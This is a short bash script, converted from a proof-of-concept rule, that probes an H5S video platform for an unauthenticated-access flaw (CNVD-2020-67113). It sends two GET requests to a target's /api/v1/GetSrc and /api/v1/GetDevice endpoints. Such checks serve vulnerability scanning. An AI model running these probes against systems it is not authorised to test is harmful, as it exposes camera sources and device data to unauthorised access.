#!/bin/bash
# Converted from pocs\h5s-video-platform-cnvd-2020-67113-unauth.yml


echo "Using ./bin/httpie.exe to run rule h5s1..."
./bin/httpie.exe GET "$1/api/v1/GetSrc"

echo "Using ./bin/httpie.exe to run rule h5s2..."
./bin/httpie.exe GET "$1/api/v1/GetDevice"
